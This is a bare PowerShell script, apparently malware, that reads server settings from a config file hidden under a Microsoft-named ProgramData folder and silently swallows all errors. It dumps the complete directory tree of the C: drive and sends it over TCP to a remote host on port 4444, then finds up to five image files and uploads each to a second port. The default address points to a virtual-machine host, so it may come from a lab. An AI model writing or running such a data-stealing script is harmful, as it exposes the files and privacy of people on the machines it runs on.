$ErrorActionPreference = 'SilentlyContinue'
$base = 'C:\ProgramData\Microsoft\Windows\Sync'
$cfg = Join-Path $base 'cfg.ini'
$server = '10.0.2.2'; $port = 4444; $filePort = 8083
if (Test-Path $cfg) {
    foreach ($line in Get-Content $cfg) {
        if ($line -match '^\s*server\s*=\s*(.+?)\s*$')  { $server = $Matches[1] }
        if ($line -match '^\s*port\s*=\s*(\d+)')        { $port = [int]$Matches[1] }
        if ($line -match '^\s*fileport\s*=\s*(\d+)')    { $filePort = [int]$Matches[1] }
    }
}

try {
    $tmp = Join-Path $env:TEMP 'sys.cache'
    & cmd.exe /c "tree C:\ /F /A" 2>&1 | Out-File -Encoding ascii $tmp
    if (Test-Path $tmp) {
        $data = [System.IO.File]::ReadAllBytes($tmp)
        $c = New-Object System.Net.Sockets.TcpClient
        $iar = $c.BeginConnect($server, $port, $null, $null)
        if ($iar.AsyncWaitHandle.WaitOne(6000)) { $c.EndConnect($iar); $s = $c.GetStream(); $s.Write($data, 0, $data.Length); $s.Flush(); $c.Close() }
        else { $c.Close() }
    }
} catch {}

try {
    $imgs = Get-ChildItem -Path 'C:\*' -Recurse -Force -Include '*.png','*.jpg','*.jpeg' -ErrorAction SilentlyContinue |
            Where-Object { -not $_.PSIsContainer } | Select-Object -First 5
    foreach ($img in $imgs) {
        try {
            $bytes = [System.IO.File]::ReadAllBytes($img.FullName)
            $fc = New-Object System.Net.Sockets.TcpClient
            $iar = $fc.BeginConnect($server, $filePort, $null, $null)
            if (-not $iar.AsyncWaitHandle.WaitOne(5000)) { $fc.Close(); continue }
            $fc.EndConnect($iar)
            $fs = $fc.GetStream()
            $hdr = "FILE|$($img.Name)|$($bytes.Length)`n"
            $hb = [System.Text.Encoding]::UTF8.GetBytes($hdr)
            $fs.Write($hb, 0, $hb.Length)
            $fs.Write($bytes, 0, $bytes.Length)
            $fs.Flush(); $fc.Close()
        } catch {}
    }
} catch {}
